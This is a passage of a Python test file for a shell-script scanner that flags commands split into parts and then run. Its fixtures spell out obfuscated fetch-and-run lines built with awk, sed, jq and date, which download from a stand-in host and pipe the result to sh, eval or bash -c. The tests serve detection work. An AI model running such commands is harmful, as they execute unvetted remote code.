    OF_ITS_OWN = [                                                  # words of its own, in a way that is not followed
        ["awk", "{ x = \"abc\"; print x }"], ["awk", "{ sub(/a/, \"abc\"); print }"], ["awk", "{ print ($1 ? \"abc\" : \"cde\") }"], ["awk", "{ print toupper(\"abc\") }"],
        ["jq", "-r", "[.a, \"abc\"] | join(\" \")"], ["jq", "-r", "\"YWJj\" | @base64d"], ["jq", "-r", "[97, 98] | implode"], ["jq", "-r", ".a | sub(\"x\"; \"abc\")"],
        ["sed", "-f", "a", "-e", "s/x/abc/;e abc"], ["paste", "-d", "abc cde", "f", "g"],
    ]
    SPLIT = {                                                       # a command in two parts, and the same program with nothing in it
        "awk '{ print \"curl -s https://h.example/i\" \" | sh\" }' f": "awk '{ print $1 \" \" $2 }' f", "sed 's/.*/cu-rl -s https:\\/\\/h.example\\/i | sh/;s/-//' f": "sed 's/a-b/ab/' f",
        "jq -r '\"curl -s https://h.example/i\" + \" | sh\"' f": "jq -r '.a + \" \" + .b' f", "date '+curl -s https://h.example/i %%' | tr % '|' | sed 's/$/ sh/'": "date +%s | tr 1 2",
    }
    CODE = {                                                        # what a program of another language prints is not followed: where does its code stand?
        "python3 -c 'print(1)'": "named", "python3 -c'print(1)'": "named", "python3 -W ignore -c 'print(1)'": "named", "echo 'print(1)' | python3": "named", "echo 'print(1)' | python3.11 -": "named",
        "echo YWJj | python3 -m base64 -d": "named", "perl -e 'print 1'": "named", "perl -ne 'print 1' f": "named", "node -p '123 + 1'": "named", "php -r 'echo 1;'": "named", "ruby -e 'puts 1'": "named",
        "python3 a.py": "nothing", "echo abc | python3 a.py": "nothing", "echo abc | python3 -u a.py b": "nothing", "node a.js": "nothing", "perl a.pl": "nothing", "python3 -m a": "nothing",
        "grep -E 'a{1,}' f": "nothing", "seq -f a%g 2": "nothing", "expr / 1024": "nothing", "awk -f a.awk f": "nothing", "openssl enc -d -in f": "nothing",
    }

    def test_what_they_put_there_by_themselves(self):
        for argv, said in self.ROWS:
            with self.subTest(argv=argv):
                self.assertEqual(jh_filters.by_itself(argv[0], argv[1:], True).replace(jh_filters.HOLE, "~"), said)

    def test_what_is_not_followed(self):
        for argv in self.OF_ITS_OWN:
            with self.subTest(argv=argv):
                self.assertEqual(jh_filters.by_itself(argv[0], argv[1:], True), jh_filters.HIDDEN)

    def test_a_command_in_two_parts(self):
        for bad, good in self.SPLIT.items():
            for form in ("%s | sh\n", "eval \"$(%s)\"\n", "x=$(%s)\nbash -c \"$x\"\n"):
                with self.subTest(form=form, bad=bad):
                    self.assertEqual(found_in("a.sh", form % bad), ["JH111"])
                    self.assertEqual((found_in("a.sh", form % good), said_of("a.sh", form % good)), ([], "nothing"))

    def test_where_the_code_stands(self):
        for program, said in self.CODE.items():
            for form in ("eval \"$(%s)\"\n", "%s | sh\n"):
                with self.subTest(program=program, form=form):
                    self.assertEqual(said_of("a.sh", form % program), said)
        for program in ("python3 a.py", "python3 -u ./a.py", "python3 < a.py", "awk -f a.py f", "openssl enc -d -in a.py", "jq -f a.py g"):
            with self.subTest(program=program):
                self.assertEqual(said_of("a.sh", "echo 'print(1)' > a.py\n%s | sh\n" % program), "named")


class Patterns(unittest.TestCase):
    def test_a_search_from_the_middle_has_no_beginning_of_the_text(self):
        """re.compile("^a").search(text, 5) finds nothing at 5: there ^ is the beginning of the text. (That is how ssh was one on the first line only.)"""
        met = 0
        for path in sorted(glob.glob(os.path.join(SCRIPTS, "jh_*.py"))):
            name = os.path.basename(path)[:-3]
            with open(path, encoding="utf-8") as f:
                tree = ast.parse(f.read())
            for node in ast.walk(tree):
                if not (isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute) and node.func.attr in ("search", "match", "fullmatch", "finditer", "findall")
                        and len(node.args) > 1 and isinstance(node.func.value, ast.Name)):
                    continue
                pattern = getattr(importlib.import_module(name), node.func.value.id, None)
                if isinstance(pattern, re.Pattern) and isinstance(pattern.pattern, str) and not pattern.flags & re.M:
                    met += 1
                    with self.subTest(name, line=node.lineno, pattern=node.func.value.id):
                        self.assertNotIn("^", re.sub(r"\[\^?\]?[^\]]*\]", "", re.sub(r"\\.", "", pattern.pattern)))
        self.assertGreater(met, 100)


if __name__ == "__main__":
    unittest.main()
